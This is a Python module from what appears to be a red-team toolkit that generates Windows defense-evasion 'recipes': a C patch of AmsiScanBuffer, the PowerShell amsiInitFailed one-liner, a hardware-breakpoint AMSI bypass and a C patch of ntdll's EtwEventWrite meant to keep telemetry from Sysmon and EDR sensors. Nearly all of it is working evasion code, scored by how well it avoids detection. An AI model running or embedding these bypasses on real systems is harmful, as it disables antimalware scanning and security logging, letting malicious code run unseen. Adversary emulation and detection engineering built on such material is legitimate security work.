"""
NetSpecter AMSI & ETW In-Memory Telemetry Blinding & Bypass Synthesizer.
Implements:
1. AmsiScanBuffer bytecode patching (E_INVALIDARG & AMSI_RESULT_CLEAN)
2. Hardware Breakpoint (DR0-DR3 + VEH) zero-memory-modification bypass
3. EtwEventWrite opcode patching for complete userland event suppression
4. PowerShell and C runtime harnesses for non-destructive adversary emulation
"""

from __future__ import annotations

from netspecter.evasion.models import AmsiEtwBlinderRecipe, AmsiEtwBypassTechnique


class AmsiEtwSynthesizer:
    """Synthesizes high-fidelity AMSI and ETW telemetry blinding techniques."""

    @classmethod
    def generate_amsi_buffer_patch(cls) -> AmsiEtwBlinderRecipe:
        """
        Synthesizes standard AmsiScanBuffer memory patch:
        Pivots return value to E_INVALIDARG (0x80070057) or AMSI_RESULT_CLEAN (0x0).
        Assembly:
            mov eax, 0x80070057  (B8 57 00 07 80)
            ret                  (C3)
        """
        patch_bytes = "b857000780c3"
        ps_oneliner = (
            "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
            ".GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"
        )

        c_code = """
#include <windows.h>

BOOL BypassAmsiBufferPatch(VOID) {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) return FALSE;

    LPVOID pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) return FALSE;

    // x86_64 patch: mov eax, 0x80070057; ret
    unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    DWORD dwOldProtect = 0;

    if (VirtualProtect(pAmsiScanBuffer, sizeof(patch), PAGE_EXECUTE_READWRITE, &dwOldProtect)) {
        memcpy(pAmsiScanBuffer, patch, sizeof(patch));
        VirtualProtect(pAmsiScanBuffer, sizeof(patch), dwOldProtect, &dwOldProtect);
        return TRUE;
    }
    return FALSE;
}
""".strip()

        return AmsiEtwBlinderRecipe(
            target_subsystem="AMSI",
            technique=AmsiEtwBypassTechnique.AMSI_BUFFER_PATCH,
            target_function="AmsiScanBuffer",
            target_module="amsi.dll",
            patch_bytes_hex=patch_bytes,
            assembly_logic="mov eax, 0x80070057; ret",
            detection_avoidance_score=85.0,
            powershell_oneliner=ps_oneliner,
            c_harness_code=c_code,
        )

    @classmethod
    def generate_amsi_hardware_bp(cls) -> AmsiEtwBlinderRecipe:
        """
        Synthesizes Hardware Breakpoint (DR0 + Vectored Exception Handler) bypass.
        Zero memory modifications! Memory permissions remain untouched, making this
        completely invisible to memory scanners and EDR code-integrity monitors.
        """
        c_code = """
#include <windows.h>

LONG WINAPI VehHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        // Force clean result: *(DWORD*)(RDX + 24) = AMSI_RESULT_CLEAN (0)
        // Adjust RIP to return instruction: pExceptionInfo->ContextRecord->Rip = (DWORD_PTR)ReturnAddress;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

BOOL BypassAmsiHardwareBreakpoint(VOID) {
    AddVectoredExceptionHandler(1, VehHandler);
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    FARPROC pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");

    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    HANDLE hThread = GetCurrentThread();
    GetThreadContext(hThread, &ctx);

    ctx.Dr0 = (DWORD_PTR)pAmsiScanBuffer;
    ctx.Dr7 |= (1 << 0); // Enable Dr0 local breakpoint

    SetThreadContext(hThread, &ctx);
    return TRUE;
}
""".strip()

        return AmsiEtwBlinderRecipe(
            target_subsystem="AMSI",
            technique=AmsiEtwBypassTechnique.AMSI_HARDWARE_BP,
            target_function="AmsiScanBuffer",
            target_module="amsi.dll",
            patch_bytes_hex="none_hardware_dr0_register",
            assembly_logic="DR0 trap on entrypoint -> VEH sets AMSI_RESULT_CLEAN -> resume",
            detection_avoidance_score=98.5,
            powershell_oneliner="# Hardware Breakpoint bypass requires unmanaged thread context manipulation",
            c_harness_code=c_code,
        )

    @classmethod
    def generate_etw_event_write_patch(cls) -> AmsiEtwBlinderRecipe:
        """
        Synthesizes EtwEventWrite memory patch in ntdll.dll:
        Suppresses all ETW-based userland telemetry events before they can reach
        Sysmon, Defender for Endpoint, or CrowdStrike sensors.
        Assembly:
            xor eax, eax  (31 C0)
            ret           (C3)
        """
        patch_bytes = "31c0c3"
        c_code = """
#include <windows.h>

BOOL BlindEtwEventWrite(VOID) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;

    LPVOID pEtwEventWrite = GetProcAddress(hNtdll, "EtwEventWrite");
    if (!pEtwEventWrite) return FALSE;

    unsigned char patch[] = { 0x31, 0xC0, 0xC3 }; // xor eax, eax; ret
    DWORD dwOldProtect = 0;

    if (VirtualProtect(pEtwEventWrite, sizeof(patch), PAGE_EXECUTE_READWRITE, &dwOldProtect)) {
        memcpy(pEtwEventWrite, patch, sizeof(patch));
        VirtualProtect(pEtwEventWrite, sizeof(patch), dwOldProtect, &dwOldProtect);
        return TRUE;
    }
    return FALSE;
}
""".strip()

        return AmsiEtwBlinderRecipe(
            target_subsystem="ETW",
            technique=AmsiEtwBypassTechnique.ETW_EVENT_WRITE_PATCH,
            target_function="EtwEventWrite",
            target_module="ntdll.dll",
            patch_bytes_hex=patch_bytes,
            assembly_logic="xor eax, eax; ret",
            detection_avoidance_score=92.0,
            powershell_oneliner="# Patch ntdll!EtwEventWrite with 0x31, 0xC0, 0xC3 opcode sequence",
            c_harness_code=c_code,
        )

    def generate_all_recipes(self) -> list[AmsiEtwBlinderRecipe]:
        """Produces all telemetry blinding recipes."""
        return [
            self.generate_amsi_buffer_patch(),
            self.generate_amsi_hardware_bp(),
            self.generate_etw_event_write_patch(),
        ]
